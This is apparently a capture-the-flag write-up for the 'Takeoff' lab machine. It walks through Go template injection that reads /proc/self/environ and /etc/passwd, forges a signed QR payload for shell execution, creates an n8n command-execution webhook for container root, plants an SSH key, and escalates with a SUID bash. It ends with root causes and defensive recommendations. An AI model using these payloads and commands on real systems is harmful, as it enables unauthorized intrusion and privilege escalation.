# Takeoff — Hard

## Overview

Target: `10.129.137.191` (`takeoff.htb`)

The target exposed SSH and an HTTP booking application:

```text
22/tcp  OpenSSH
80/tcp  nginx -> HTB Airways Booking
```

The web application was written in Go using the Echo framework. The compromise chain was:

```text
Ticket-note SSTI
    -> arbitrary file read through .File
    -> recover QR HMAC key and n8n API key
    -> forge a signed QR code
    -> command execution as www-data
    -> create an n8n Execute Command workflow
    -> root command execution in the n8n container
    -> access the host user's bind-mounted home directory
    -> SSH as kpark
    -> SUID Bash privilege escalation
```

---

## 1. Initial enumeration

The landing page identified the service as **HTB Airways Booking**. The response headers revealed the reverse proxy and framework:

```text
Server: nginx
X-Powered-By: Echo
```

The application required an account before a flight could be booked. The relevant endpoints were:

```text
/sign-up
/sign-in
/search
/search/results
/schedules/{schedule_id}
/book/start
/book/{pnr}/passengers
/book/{pnr}/payment
/book/{pnr}/confirmation
/trips/{pnr}
```

A saved payment card was required to complete a booking. After creating an account, adding a test card, and booking a flight, the trip-management page exposed a notes feature:

```text
POST /tickets/{pnr}/notes
GET  /tickets/{pnr}/download
```

The working booking during the assessment used PNR `4RK9JP`.

---

## 2. SSTI in ticket notes

The notes form accepted a `notes` parameter. A basic Go template expression was used as a probe:

```gotemplate
{{ "SSTI_PROBE" }}
```

The trip page displayed the expression literally and escaped the template syntax. The expression was evaluated only when the ticket PDF was generated through `/tickets/{pnr}/download`.

This confirmed server-side template injection in the PDF-generation path. The renderer used Go's `text/template` package.

### Finding the file-read method

The initial tests focused on global template functions such as `env`, `readFile`, and `cat`. Those functions were not registered. The useful primitive was instead a method on the root template context:

```gotemplate
{{.File `/proc/self/environ`}}
```

The payload caused the PDF renderer to read and print the selected file. Arbitrary file reads were also confirmed with:

```gotemplate
{{.File `/etc/passwd`}}
```

The process environment contained the secrets needed for the next stages. The values are redacted here:

```text
TICKET_VALIDATION_TOKEN=<redacted>
N8N_API_KEY=<redacted>
```

The application was running as `www-data`:

```text
USER=www-data
HOME=/var/www
```

The important lesson was that `File` was exposed as a method on the context object, not as a standalone template function.

---

## 3. QR-code structure

The trip page contained a QR code. It was extracted and decoded with `zbarimg`:

```bash
zbarimg --raw -q qr.png > qr.raw
```

The QR content was Base64-encoded. After decoding it, the data consisted of a Go Gob payload followed by a 32-byte HMAC-SHA256 signature:

```text
Gob payload || HMAC-SHA256 signature
```

The Gob payload represented `gob.VerifyTicketAuthenticity` and contained a `Data` field with compact JSON similar to:

```json
{
  "PNR":"4RK9JP",
  "Token":"<ticket token>",
  "Seat":"1A",
  "Passenger":"Lab User",
  "NotifyCmd":"check-in-notify --pnr 4RK9JP --email <account-email>"
}
```

The check-in endpoint accepted the Base64 QR data in JSON:

```text
POST /api/check-in
Content-Type: application/json

{"qr_data":"<base64 QR payload>"}
```

Submitting the original QR code succeeded and echoed the decoded structure.

### HMAC construction

The signature was calculated as:

```text
HMAC-SHA256(gob_payload, TICKET_VALIDATION_TOKEN)
```

The signature was appended to the Gob payload before Base64 encoding.

A normal struct encoding did not reproduce the original Gob bytes. The server encoded an interface containing a registered pointer type:

```go
type VerifyTicketAuthenticity struct {
    Data []byte
}

gob.Register(&VerifyTicketAuthenticity{})

var value interface{} = &VerifyTicketAuthenticity{Data: jsonData}
encoder.Encode(&value)
```

The type was defined in a package named `gob`, producing the wire name:

```text
*gob.VerifyTicketAuthenticity
```

Reproducing this encoding yielded a byte-for-byte match with the original payload. That verified the Gob structure and the HMAC construction before modifying the command field.

---

## 4. Forged QR and RCE as www-data

A new Gob payload was created with a modified `NotifyCmd`, signed with the recovered `TICKET_VALIDATION_TOKEN`, and submitted to `/api/check-in`.

A callback command confirmed server-side command execution:

```text
GET /cb?x=uid=33(www-data)_gid=33(www-data)_groups=33(www-data)
```

The command ran as:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The `NotifyCmd` value was executed through a shell. A local helper was used to generate the signed Gob payload, submit it, and return command output through an HTTP callback.

At this point, the application provided arbitrary command execution as `www-data`.

---

## 5. Local service enumeration

From the `www-data` execution context, local services included:

```text
127.0.0.1:3000  htb-air
127.0.0.1:3306  MySQL
127.0.0.1:5678  n8n
```

Docker was installed and its socket was present:

```text
/usr/bin/docker
/var/run/docker.sock
```

Direct Docker access was unavailable because `www-data` was not a member of the `docker` group:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
permission denied while trying to connect to the Docker API
```

The n8n API was available on localhost. The leaked `N8N_API_KEY` authenticated successfully:

```bash
curl http://127.0.0.1:5678/api/v1/workflows \
  -H 'X-N8N-API-KEY: <N8N_API_KEY>'
```

Existing workflows included:

```text
Schedule Change Alerter
Daily Ops Summary
Booking Confirmation
No-Show Detector
Check-In Notify
```

The existing `Check-In Notify` workflow confirmed that webhook-triggered workflows were enabled. The API also permitted creating and activating workflows.

---

## 6. Root command execution through n8n

A workflow named `pwn-exec` was created through the n8n REST API:

```text
Workflow ID: Cw89lqmVL2LZUaCX
Webhook:    /webhook/pwnexec
Nodes:      Webhook -> Execute Command
Status:     active
```

The Execute Command node used the command supplied in the webhook body:

```text
={{ $json["body"]["cmd"] }}
```

The workflow was triggered from the `www-data` foothold:

```bash
curl -sS -X POST http://127.0.0.1:5678/webhook/pwnexec \
  -H 'Content-Type: application/json' \
  --data '{"cmd":"id; true"}'
```

The response confirmed root command execution inside the n8n container:

```json
{
  "exitCode": 0,
  "stderr": "",
  "stdout": "uid=0(root) gid=0(root) groups=0(root)"
}
```

The first diagnostic command ended with `grep`, which returned a non-zero status when no match was found. n8n treated that as a workflow error. Appending `true` ensured that the command completed successfully when output was collected.

---

## 7. User flag and the bind mount

The root workflow exposed the n8n container's `/root` directory:

```text
/root/user.txt
/root/.n8n
/root/.cache
```

The user flag was read through the root Execute Command node.

The container's `/root` directory was bind-mounted to the host user's home directory, `/home/kpark`. This explained why files created under `/root` in the container appeared in the host user's home directory.

---

## 8. SSH access as kpark

An Ed25519 key pair was generated locally:

```bash
ssh-keygen -t ed25519 -N '' -f /tmp/takeoff-ssh/id_ed25519
```

The root n8n workflow wrote the public key to:

```text
/root/.ssh/authorized_keys
```

Because of the bind mount, the corresponding host file was:

```text
/home/kpark/.ssh/authorized_keys
```

The SSH directory and key file were then assigned to `kpark` with restrictive permissions:

```text
/root/.ssh                   0700  kpark:kpark
/root/.ssh/authorized_keys   0600  kpark:kpark
```

Key-based SSH access succeeded:

```bash
ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/tmp/takeoff-ssh/known_hosts \
    -o IdentitiesOnly=yes \
    -i /tmp/takeoff-ssh/id_ed25519 \
    kpark@10.129.137.191
```

The resulting session was:

```text
uid=1001(kpark) gid=1001(kpark) groups=1001(kpark)
kpark
takeoff.htb
```

And we get the user flag 

---

## 9. Final privilege escalation

From the SSH session as `kpark`, Bash was copied into the writable home directory:

```bash
cp /bin/bash /home/kpark/bash
chmod 755 /home/kpark/bash
```

The n8n root workflow then modified the corresponding container path:

```bash
chown root:root /root/bash
chmod 4755 /root/bash
```

Since `/root` in the container mapped to `/home/kpark` on the host, the copied Bash binary became root-owned and SUID:

```text
-rwsr-xr-x 1 root root ... /home/kpark/bash
```

The SUID Bash binary was started with privilege preservation:

```bash
/home/kpark/bash -p
```

The resulting shell had effective UID 0. The root flag was read from:

```text
/root/root.txt
```

This completed the attack chain.

---

## Root causes

The compromise required several independent configuration and design failures:

1. User-controlled ticket notes were evaluated as Go templates.
2. The template context exposed an unrestricted file-reading method.
3. Sensitive signing and API keys were available in the application environment.
4. The QR code stored a shell command in signed data.
5. The HMAC key became recoverable through the SSTI file-read primitive.
6. The check-in handler executed `NotifyCmd` through a shell.
7. The n8n API key permitted creation and activation of arbitrary workflows.
8. n8n executed commands as root inside its container.
9. The container bind-mounted the host user's home directory into the root container environment.
10. The bind mount enabled both SSH key installation and creation of a root-owned SUID binary.

---

## Defensive recommendations

- Treat ticket notes as plain text. Never evaluate user input as a Go template.
- Remove unrestricted file-reading methods from template contexts.
- If templates require file access, enforce a strict allowlist and canonical-path checks.
- Keep signing keys and API keys in a protected secret store rather than exposing them through process environments.
- Replace shell commands in QR data with fixed action identifiers mapped to server-side functions.
- Avoid passing user-controlled values to a shell. Use direct process execution with fixed arguments where execution is unavoidable.
- Restrict the n8n API key to the minimum required permissions.
- Run n8n as a non-root user and disable or restrict the Execute Command node.
- Never bind-mount a host user's home directory into a root container.
- Prefer read-only mounts and drop unnecessary Linux capabilities.
- Monitor for unexpected changes to `authorized_keys` and for new SUID binaries.
